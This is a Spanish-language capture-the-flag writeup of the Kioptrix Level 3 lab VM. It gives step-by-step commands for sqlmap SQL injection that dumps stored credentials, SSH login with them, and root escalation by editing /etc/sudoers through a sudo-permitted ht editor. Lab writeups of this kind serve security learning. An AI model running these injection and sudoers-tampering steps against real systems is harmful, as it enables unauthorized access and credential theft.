# Kioptrix Level 3 — Writeup

**Dificultad:** Principiante-Intermedio  
**SO objetivo:** Ubuntu 8.04 Hardy Heron  
**Técnicas:** SQL Injection (sqlmap), SSH, Sudo Misconfiguration (ht editor)  

## Resumen

Vector de entrada: SQLi en galería Gallarific (`gallery.php?id=1`) → dump de tabla `dev_accounts` con credenciales → SSH como `loneferret` → escalada via sudo misconfiguration con editor `ht` para modificar `/etc/sudoers` → root.

## Entorno

| Dato | Valor |
|------|-------|
| IP objetivo | 192.168.56.104 |
| IP atacante | 192.168.56.101 |
| OS objetivo | Ubuntu 8.04 Hardy Heron |
| Stack web | Apache 2.2.8, PHP 5.2.4, MySQL >= 4.1 |
| CMS | LotusCMS + Gallarific gallery |

## 1. Reconocimiento

nmap -sV 192.168.56.104

Servicios: 22/tcp SSH, 80/tcp Apache 2.2.8 (LotusCMS)

Agregar dominio al /etc/hosts:
echo "192.168.56.104 kioptrix3.com" | sudo tee -a /etc/hosts

## 2. SQL Injection — Gallarific

URL vulnerable: http://kioptrix3.com/gallery/gallery.php?id=1

sqlmap -u "http://kioptrix3.com/gallery/gallery.php?id=1" --dbs --batch
sqlmap -u "http://kioptrix3.com/gallery/gallery.php?id=1" -D gallery --tables --batch
sqlmap -u "http://kioptrix3.com/gallery/gallery.php?id=1" -D gallery -T dev_accounts --dump --batch

Credenciales obtenidas: dreg/Mast3r, loneferret/starwars

## 3. Acceso SSH

ssh -oHostKeyAlgorithms=+ssh-rsa loneferret@192.168.56.104
Password: starwars

## 4. Escalada de Privilegios — sudo ht

sudo -l muestra: (root) NOPASSWD: /usr/local/bin/ht

export TERM=xterm
sudo ht

F3 → /etc/sudoers → modificar linea loneferret:
loneferret ALL=(ALL) NOPASSWD: ALL

F2 guardar, F10 salir.

sudo su → uid=0(root)

## Lecciones aprendidas

- Dominios en CTFs pueden requerir entrada en /etc/hosts.
- sqlmap cachea resultados, reusar con --batch acelera iteraciones.
- SSH servers antiguos requieren -oHostKeyAlgorithms=+ssh-rsa.
- Herramientas en sudoers con capacidad de editar archivos = escalada (GTFOBins).
- export TERM=xterm necesario antes de editores en shells SSH.
- flameshot en VirtualBox requiere useX11LegacyScreenshot=true.

## Referencias

- https://www.vulnhub.com/entry/kioptrix-level-12-3,24/
- https://gtfobins.github.io/gtfobins/ht/
- https://www.exploit-db.com/exploits/15891
